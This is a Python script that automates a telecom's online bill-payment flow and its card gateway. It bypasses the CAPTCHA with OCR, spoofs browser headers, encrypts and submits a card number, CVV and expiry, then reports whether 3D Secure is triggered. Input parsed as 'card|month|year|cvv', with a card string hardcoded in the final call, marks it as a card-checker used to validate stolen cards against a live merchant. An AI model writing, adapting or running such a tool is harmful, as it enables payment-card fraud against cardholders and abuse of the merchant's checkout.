import requests
from urllib.parse import quote_plus
import gzip
from io import BytesIO
from urllib.parse import parse_qs
from bs4 import BeautifulSoup
import json
import os
import base64
import re
from colorama import init, Fore, Back, Style
from itertools import zip_longest
import time
import threading
import ddddocr
import cv2
import numpy as np
from Crypto.Cipher import PKCS1_OAEP
from Crypto.PublicKey import RSA
from cryptography.hazmat.primitives import hashes
from cryptography.hazmat.primitives.asymmetric import padding
from Crypto.PublicKey import RSA
from Crypto.Cipher import PKCS1_OAEP
from urllib.parse import urlparse, parse_qs

ocr = ddddocr.DdddOcr(beta=True, show_ad=False)
ocr.set_ranges("0123456789abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ")

def solve_base64_captcha(b64_string: str) -> str:
    print(b64_string)
    # Strip data URI prefix if present (e.g., "data:image/png;base64,...")
    if "," in b64_string:
        b64_string = b64_string.split(",", 1)[1]

    raw_bytes = base64.b64decode(b64_string)
    return ocr.classification(raw_bytes)

def extract_image_text(payload):
    if payload.get("success") is not True:
            raise ValueError("Image request was not successful")
    data = payload.get("data") or {}
    captcha_id = data.get("id")
    image = data.get("image")

    if captcha_id is None:
        raise ValueError("Image response is missing an id")
    if not isinstance(image, str) or not image:
        raise ValueError("Image response is missing an image")

    return captcha_id, image

def extract_success(payload):
    if not isinstance(payload, dict) or not isinstance(payload.get("success"), bool):
            raise ValueError("Response is missing a boolean success value")
    
    success = payload["success"]
    data = payload.get("data")
    
    if not success:
        session_id = data.get("session_id") if isinstance(data, dict) else None
        return False, session_id
    
    if not isinstance(data, dict):
        raise ValueError("Response is missing a data object")
    
    session_id = data.get("session_id")
    if not isinstance(session_id, str) or not session_id:
        raise ValueError("Response is missing a valid session_id")
    
    return success, session_id

def extract_card_info_as_array(json_data):
    # Parse if input is a JSON string, otherwise use it directly if it's already a dict
    if isinstance(json_data, str):
        data = json.loads(json_data)
    else:
        data = json_data
        
    # Extract fields into a list/array
    # Index order: [0]: paddedPan, [1]: bin8, [2]: issuer, [3]: brand, [4]: country, [5]: ipCountry
    card_array = [
        data.get("tokenId"),
        data.get("paddedPan"),
        data.get("bin8"),
        data.get("issuer"),
        data.get("brand"),
        data.get("country"),
        data.get("ipCountry")
    ]
    
    return card_array

def extract_transaction_id(response_text):
    match_app_data = re.search(r'window\.appData\s*=\s*(\{.+?\});', response_text, re.DOTALL)
    
    if match_app_data:
        try:
            data = json.loads(match_app_data.group(1))
            return {
                "transaction_id": data.get("transaction", {}).get("id"),
                "pomeloJsKey": data.get("pomeloJsKey")
            }
        except json.JSONDecodeError:
            pass
            
    tx_match = re.search(r'"transaction":\s*\{\s*"id":\s*"([^"]+)"', response_text)
    key_match = re.search(r'"pomeloJsKey"\s*:\s*"([^"]+)"', response_text)
    
    return {
        "transaction_id": tx_match.group(1) if tx_match else None,
        "pomeloJsKey": key_match.group(1) if key_match else None
    }

def extract_payment_config(response_text):
    try:
        data = json.loads(response_text.strip())
        public_key_obj = data.get("publicKey", {})
        return {
            "publicKeyId": public_key_obj.get("publicKeyId"),
            "publicKeyPem": public_key_obj.get("publicKeyPem"),
            "tid": data.get("tid"),
            "mid": data.get("mid"),
            "apiKey": data.get("apiKey"),
            "binLookupUrl": data.get("binLookupUrl")
        }
    except json.JSONDecodeError:
        pass

    pk_id_match = re.search(r'"publicKeyId"\s*:\s*"([^"]+)"', response_text)
    pk_pem_match = re.search(r'"publicKeyPem"\s*:\s*"([^"]+)"', response_text)
    tid_match = re.search(r'"tid"\s*:\s*"([^"]+)"', response_text)
    mid_match = re.search(r'"mid"\s*:\s*"([^"]+)"', response_text)
    api_key_match = re.search(r'"apiKey"\s*:\s*"([^"]+)"', response_text)
    bin_url_match = re.search(r'"binLookupUrl"\s*:\s*"([^"]+)"', response_text)

    public_key_pem = pk_pem_match.group(1).replace(r"\n", "\n") if pk_pem_match else None

    return {
        "publicKeyId": pk_id_match.group(1) if pk_id_match else None,
        "publicKeyPem": public_key_pem,
        "tid": tid_match.group(1) if tid_match else None,
        "mid": mid_match.group(1) if mid_match else None,
        "apiKey": api_key_match.group(1) if api_key_match else None,
        "binLookupUrl": bin_url_match.group(1) if bin_url_match else None
    }

def encrypt(public_key_pem, ccnum, cvv, ccmm, ccyy):
    def do_encrypt():
        expiry = f"{ccmm}/{ccyy}"

        # Parse the JSON data
        rsa_key = RSA.import_key(public_key_pem)

        # Create a cipher object for encryption
        cipher = PKCS1_OAEP.new(rsa_key)

        # Encrypt a text
        encrypted_ccnum1 = cipher.encrypt(ccnum.encode())
        encrypted_cvv1 = cipher.encrypt(cvv.encode())
        encrypted_expiry1 = cipher.encrypt(expiry.encode())

        encrypted_ccnum = base64.b64encode(encrypted_ccnum1).decode()
        encrypted_cvv = base64.b64encode(encrypted_cvv1).decode()
        encrypted_expiry = base64.b64encode(encrypted_expiry1).decode()

        return encrypted_ccnum, encrypted_cvv, encrypted_expiry

    return do_encrypt()

def extract_3ds_tokens(html_content):
    creq_exists = bool(re.search(r'<input[^>]+name=["\']creq["\']', html_content))

    # Extract 'authResponse' value if present
    auth_match = re.search(r'<input[^>]+name=["\']authResponse["\'][^>]+value=["\']([^"\']*)["\']', html_content)
    auth_response = auth_match.group(1) if auth_match else None

    # Extract form action URL
    action_match = re.search(r'<form[^>]+action=["\']([^"\']+)["\']', html_content)
    form_action = action_match.group(1) if action_match else None

    return creq_exists, auth_response, form_action

def send_request(line):
    line = line.strip()
    if line:
        components = line.split('|')

        if len(components) == 4:
            ccnum = components[0]
            ccmm = components[1]
            ccyy = components[2]
            cvv = components[3]

        else:
            print(
                "Invalid input format. Expected: 'credit_card_number|expiration_month|expiration_year|cvv'")
            
    session = requests.Session()
    url = 'https://dialog.lk/selfcare-proxy?r=pay-bill/get-number-info'
    headers = {
        "Sec-Ch-Ua-Platform": '"Windows"',
        "Lang": "en",
        "Accept-Language": "en-US,en;q=0.9",
        "Sec-Ch-Ua": '"Not-A.Brand";v="24", "Chromium";v="146"',
        "Sec-Ch-Ua-Mobile": "?0",
        "Uuid": "208420af-f344-4c90-b5a5-515c7b7703aa",
        "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/146.0.0.0 Safari/537.36",
        "Accept": "application/json, text/plain, */*",
        "Content-Type": "application/json",
        "Origin": "https://dialog.lk",
        "Sec-Fetch-Site": "same-origin",
        "Sec-Fetch-Mode": "cors",
        "Sec-Fetch-Dest": "empty",
        "Referer": "https://dialog.lk/reload-and-pay",
        "Accept-Encoding": "gzip, deflate, br",
        "Priority": "u=1, i"
    }

    data = {
        "number": "0743559489"
    }

    response = session.post(url, headers=headers, json=data)
    if response.status_code == 200:
        return send_request2(session)
    else:
        print(Fore.RED + "1st request failed")

def send_request2(session):
    url = 'https://dialog.lk/ipg/capcha/generate/sc_payment_flow'

    headers = {
        "Sec-Ch-Ua-Platform": '"Windows"',
        "Accept-Language": "en-US,en;q=0.9",
        "Accept": "application/json, text/plain, */*",
        "Sec-Ch-Ua": '"Not-A.Brand";v="24", "Chromium";v="146"',
        "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/146.0.0.0 Safari/537.36",
        "Sec-Ch-Ua-Mobile": "?0",
        "Sec-Fetch-Site": "same-origin",
        "Sec-Fetch-Mode": "cors",
        "Sec-Fetch-Dest": "empty",
        "Referer": "https://dialog.lk/reload-and-pay",
        "Accept-Encoding": "gzip, deflate, br",
        "Priority": "u=1, i"
    }

    response = session.get(url, headers=headers)
    if response.status_code == 200:
        extracted_image = extract_image_text(response.json())
        captcha_id, extracted_image = extract_image_text(response.json())
        captchaimage = solve_base64_captcha(extracted_image)
        send_request3(session, captcha_id, captchaimage)
    else:
        print(Fore.RED + "2nd request failed")

def send_request3(session, captcha_id, captchaimage):
    url = 'https://dialog.lk/reload-and-pay/create'

    headers = {
        'Sec-Ch-Ua-Platform': '"Windows"',
        'Accept-Language': 'en-US,en;q=0.9',
        'Accept': 'application/json, text/plain, */*',
        'Sec-Ch-Ua': '"Not-A.Brand";v="24", "Chromium";v="146"',
        'Content-Type': 'application/json',
        'Sec-Ch-Ua-Mobile': '?0',
        'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/146.0.0.0 Safari/537.36',
        'Origin': 'https://dialog.lk',
        'Sec-Fetch-Site': 'same-origin',
        'Sec-Fetch-Mode': 'cors',
        'Sec-Fetch-Dest': 'empty',
        'Referer': 'https://dialog.lk/reload-and-pay',
        'Accept-Encoding': 'gzip, deflate, br',
        'Priority': 'u=1, i',
    }

    data = {
        "lang": "en",
        "payment_type": "PAYBILL",
        "payment_method": "GENIE",
        "payment_amount": 100,
        "payments": [
            {
                "recharge_type": "RELOAD",
                "msisdn": "743559489",
                "recharge_amount": "100",
            },
            {
                "recharge_type": "VOICE_SMS_CARD",
                "msisdn": "743559489",
                "recharge_amount": "0",
            },
            {
                "recharge_type": "DATA_CARD",
                "msisdn": "743559489",
                "recharge_amount": "0",
            },
        ],
        "capcha_id": captcha_id,
        "capcha_text": f"{captchaimage}",
    }

    print(data)

    response = session.post(url, headers=headers, json=data)
    if response.status_code == 200:
        response_json = response.json()
        success, session_id = extract_success(response_json)
        if success == True:
            send_request4(session, captcha_id, session_id)
        else:
            print(Fore.RED + "Request failed" + Fore.RESET)
    else:
        print(Fore.RED + "3rd request failed" + Fore.RESET)

def send_request4(session, captcha_id, session_id):
    url = f'https://dialog.lk/ipg/open-ipg/request?type=GENIE&amount=100&app_ref=sc_payment_flow&app_ref_id={session_id}&account_number=743559489&capcha_id={captcha_id}&lang=en'

    headers = {
        "Sec-Ch-Ua-Platform": '"Windows"',
        "Accept-Language": "en-US,en;q=0.9",
        "Accept": "application/json, text/plain, */*",
        "Sec-Ch-Ua": '"Not-A.Brand";v="24", "Chromium";v="146"',
        "Content-Type": "application/json",
        "Sec-Ch-Ua-Mobile": "?0",
        "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/146.0.0.0 Safari/537.36",
        "Origin": "https://dialog.lk",
        "Sec-Fetch-Site": "same-origin",
        "Sec-Fetch-Mode": "cors",
        "Sec-Fetch-Dest": "empty",
        "Referer": "https://dialog.lk/reload-and-pay",
        "Accept-Encoding": "gzip, deflate, br",
        "Priority": "u=1, i"
    }

    response = session.get(url, headers=headers)
    if response.status_code == 200:
        response_text = response.text
        extracted_data = extract_transaction_id(response_text)
        transaction_id = extracted_data.get("transaction_id")
        pomelo_js_key = extracted_data.get("pomeloJsKey")
        if transaction_id:
            send_request5(session, transaction_id, pomelo_js_key, session_id)
        else:
            print(Fore.RED + "Transaction ID not found")
    else:
        print(Fore.RED + "4th request failed")

def send_request5(session, transaction_id, pomelo_js_key, session_id):
    url = f'https://api.geniebiz.lk/public-client/credentials/{transaction_id}'

    headers = {
        "Authorization": f"{pomelo_js_key}",
        "Accept-Language": "en-US,en;q=0.9",
        "Sec-Ch-Ua": '"Not-A.Brand";v="24", "Chromium";v="146"',
        "Content-Type": "application/json",
        "Sec-Ch-Ua-Mobile": "?0",
        "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/146.0.0.0 Safari/537.36",
        "Accept": "*/*",
        "Origin": "https://transaction.geniebiz.lk",
        "Sec-Fetch-Site": "same-site",
        "Sec-Fetch-Mode": "cors",
        "Sec-Fetch-Dest": "empty",
        "Accept-Encoding": "gzip, deflate, br",
        "Priority": "u=1, i"
    }

    response = session.get(url, headers=headers)
    if response.status_code == 200:
        response_text = response.text
        payment_config = extract_payment_config(response_text)
        publicKeyId = payment_config.get("publicKeyId")
        public_key_pem = payment_config.get("publicKeyPem")
        tid = payment_config.get("tid")
        mid = payment_config.get("mid")
        api_key = payment_config.get("apiKey")
        bin_lookup_url = payment_config.get("binLookupUrl")
        ccnum = "4971710007000699"
        cvv = "420"
        ccmm = "12"
        ccyy = "32"
        encdata = encrypt(public_key_pem, ccnum, cvv, ccmm, ccyy)
        encrypted_ccnum, encrypted_cvv, encrypted_expiry = encdata
        send_request6(session, session_id, pomelo_js_key, transaction_id, tid, mid, api_key, encrypted_ccnum, encrypted_cvv, encrypted_expiry ,ccmm, ccyy, publicKeyId)
    else:
        print(Fore.RED + "5th request failed")

def send_request6(session, session_id, pomelo_js_key, transaction_id, tid, mid, api_key, encrypted_ccnum, encrypted_cvv, encrypted_expiry, ccmm, ccyy, publicKeyId):
    url = f'https://api.geniebiz.lk/public-client/bin-lookup/{transaction_id}'

    headers = {
        "Host": "api.geniebiz.lk",
        "Content-Length": "1261",
        "Sec-Ch-Ua-Platform": '"Windows"',
        "Authorization": f"{pomelo_js_key}",
        "Accept-Language": "en-US,en;q=0.9",
        "Sec-Ch-Ua": '"Not-A.Brand";v="24", "Chromium";v="146"',
        "Content-Type": "application/json",
        "Sec-Ch-Ua-Mobile": "?0",
        "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/146.0.0.0 Safari/537.36",
        "Accept": "*/*",
        "Origin": "https://transaction.geniebiz.lk",
        "Sec-Fetch-Site": "same-site",
        "Sec-Fetch-Mode": "cors",
        "Sec-Fetch-Dest": "empty",
        "Accept-Encoding": "gzip, deflate, br",
        "Priority": "u=1, i"
    }

    data = {
        "encryptedCardNumber": f"{encrypted_ccnum}",
        "encryptedCardSecurityCode": f"{encrypted_cvv}",
        "encryptedCardExpiry": f"{encrypted_expiry}",
        "cardHolderName": "adsa dsadas",
        "encryptedCardExpiryMonth": f"{ccmm}",
        "encryptedCardExpiryYear": f"{ccyy}",
        "encSerialId": f"{publicKeyId}"
    }

    response = session.post(url, headers=headers, json=data)
    if response.status_code == 200:
        card_info_array = extract_card_info_as_array(response.text)
        send_request7(session, session_id, pomelo_js_key, card_info_array, transaction_id, tid, mid, api_key, encrypted_ccnum, encrypted_cvv, encrypted_expiry, ccmm, ccyy, publicKeyId)
    else:
        print(Fore.RED + "6th request failed")

def send_request7(session, session_id, pomelo_js_key, card_info_array, transaction_id, tid, mid, api_key, encrypted_ccnum, encrypted_cvv, encrypted_expiry, ccmm, ccyy, publicKeyId):
    url = 'https://api.geniebiz.lk/public-client/transactions/next-action'

    headers = {
        "Sec-Ch-Ua-Platform": '"Windows"',
        "Authorization": f"{pomelo_js_key}",
        "Accept-Language": "en-US,en;q=0.9",
        "Sec-Ch-Ua": '"Not-A.Brand";v="24", "Chromium";v="146"',
        "Content-Type": "application/json",
        "Sec-Ch-Ua-Mobile": "?0",
        "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/146.0.0.0 Safari/537.36",
        "Accept": "*/*",
        "Origin": "https://transaction.geniebiz.lk",
        "Sec-Fetch-Site": "same-site",
        "Sec-Fetch-Mode": "cors",
        "Sec-Fetch-Dest": "empty",
        "Accept-Encoding": "gzip, deflate, br",
        "Priority": "u=1, i"
    }

    data = {
        "action": "RATE_OPTIONS",
        "transactionId": f"{transaction_id}",
        "cardBrand": f"{card_info_array[4]}",
        "cardIssuer": f"{card_info_array[3]}",
        "cardCountry": f"{card_info_array[5]}",
        "bin8": f"{card_info_array[2]}",
        "tokenId": f"{card_info_array[0]}",
        "paddedPan": f"{card_info_array[1]}",
        "cardName": "adsa dsadas",
        "ipCountry": f"{card_info_array[6]}",
        "javaEnabled": False,
        "javascriptEnabled": True,
        "language": "en-US",
        "colorDepth": 32,
        "screenHeight": 1080,
        "screenWidth": 1920,
        "tz": -330,
        "userAgent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/146.0.0.0 Safari/537.36"
    }

    response = session.post(url, headers=headers, json=data)
    if response.status_code == 200:
        send_request8(session, session_id, pomelo_js_key, card_info_array, transaction_id, tid, mid, api_key, encrypted_ccnum, encrypted_cvv, encrypted_expiry, ccmm, ccyy, publicKeyId)
    else:
        print(Fore.RED + "7th request failed")

def send_request8(session, session_id, pomelo_js_key, card_info_array, transaction_id, tid, mid, api_key, encrypted_ccnum, encrypted_cvv, encrypted_expiry, ccmm, ccyy, publicKeyId):
    url = f'https://api.geniebiz.lk/modirum/render-tds?transactionId={transaction_id}'

    headers = {
        "Sec-Ch-Ua": '"Not-A.Brand";v="24", "Chromium";v="146"',
        "Sec-Ch-Ua-Mobile": "?0",
        "Sec-Ch-Ua-Platform": '"Windows"',
        "Accept-Language": "en-US,en;q=0.9",
        "Upgrade-Insecure-Requests": "1",
        "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/146.0.0.0 Safari/537.36",
        "Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7",
        "Sec-Fetch-Site": "same-site",
        "Sec-Fetch-Mode": "navigate",
        "Sec-Fetch-User": "?1",
        "Sec-Fetch-Dest": "document",
        "Accept-Encoding": "gzip, deflate, br",
        "Priority": "u=0, i"
    }

    response = session.get(url, headers=headers)
    if response.status_code == 200:
        has_creq, auth_response_value, form_action = extract_3ds_tokens(response.text)
        if has_creq == True:
            print(Fore.GREEN + "3DS is required")
        else:
            send_request9(session, session_id, pomelo_js_key, auth_response_value, form_action, card_info_array, transaction_id, tid, mid, api_key, encrypted_ccnum, encrypted_cvv, encrypted_expiry, ccmm, ccyy, publicKeyId)
    else:
        print(Fore.RED + "8th request failed")

def send_request9(session, session_id, pomelo_js_key, auth_response_value, form_action, card_info_array, transaction_id, tid, mid, api_key, encrypted_ccnum, encrypted_cvv, encrypted_expiry, ccmm, ccyy, publicKeyId):
    url = f'{form_action}'

    headers = {
        'Cache-Control': 'max-age=0',
        'Sec-Ch-Ua': '"Not-A.Brand";v="24", "Chromium";v="146"',
        'Sec-Ch-Ua-Mobile': '?0',
        'Sec-Ch-Ua-Platform': '"Windows"',
        'Accept-Language': 'en-US,en;q=0.9',
        'Origin': 'https://api.geniebiz.lk',
        'Content-Type': 'application/x-www-form-urlencoded',
        'Upgrade-Insecure-Requests': '1',
        'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/146.0.0.0 Safari/537.36',
        'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7',
        'Sec-Fetch-Site': 'cross-site',
        'Sec-Fetch-Mode': 'navigate',
        'Sec-Fetch-Dest': 'document',
        'Referer': 'https://api.geniebiz.lk/',
        'Accept-Encoding': 'gzip, deflate, br',
        'Priority': 'u=0, i',
        'Connection': 'keep-alive',
    }

    data = { 
        "authResponse": f"{auth_response_value}"
    }

    new_session = requests.Session()

    response = new_session.post(url, headers=headers, data=data, allow_redirects=False)
    if response.status_code == 301:
        redirect_location = response.headers.get('Location')
        print(Fore.CYAN + f"Redirecting to: {redirect_location}")
        send_request10(session, redirect_location)
    else:
        print(response.text)
        print(Fore.RED + f"9th request failed with status: {response.status_code}")
        print(Fore.RED + "9th request failed")

def send_request10(session, redirect_location):
    url = f'{redirect_location}'

    headers = {
        "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/80.0.3987.149 Safari/537.36",
        "Pragma": "no-cache",
        "Accept": "*/*",
    }

    response = session.get(url, headers=headers, allow_redirects=False)

    if response.status_code == 302:
        redirect_location = response.headers.get('Location')
        send_request11(session, redirect_location)
    else:
        print(Fore.RED + f"10th request failed with status: {response.status_code}")

def send_request11(session, redirect_location):
    url = f'{redirect_location}'

    headers = {
        "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/80.0.3987.149 Safari/537.36",
        "Pragma": "no-cache",
        "Accept": "*/*",
    }

    response = session.get(url, headers=headers, allow_redirects=False)

    if response.status_code == 302:
        redirect_location = response.headers.get('Location')

        parsed_url = urlparse(redirect_location)
        query_params = parse_qs(parsed_url.query)

        state = query_params.get('state', [None])[0]
        reason = query_params.get('reason', [None])[0]

        send_request12(session, redirect_location, state, reason)
    else:
        print(Fore.RED + f"11th request failed with status: {response.status_code}")

def send_request12(session, redirect_location, state, reason):
    url = f'{redirect_location}'

    headers = {
        "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/80.0.3987.149 Safari/537.36",
        "Pragma": "no-cache",
        "Accept": "*/*",
    }

    response = session.get(url, headers=headers)

    if response.status_code == 200:
        print(redirect_location)
        print(Fore.CYAN + f"State: {state}")
        print(Fore.CYAN + f"Reason: {reason}")
        print(Fore.GREEN + "12th request succeeded")
    else:
        print(Fore.RED + f"12th request failed with status: {response.status_code}")

send_request("4971710007000699|12|32|420")
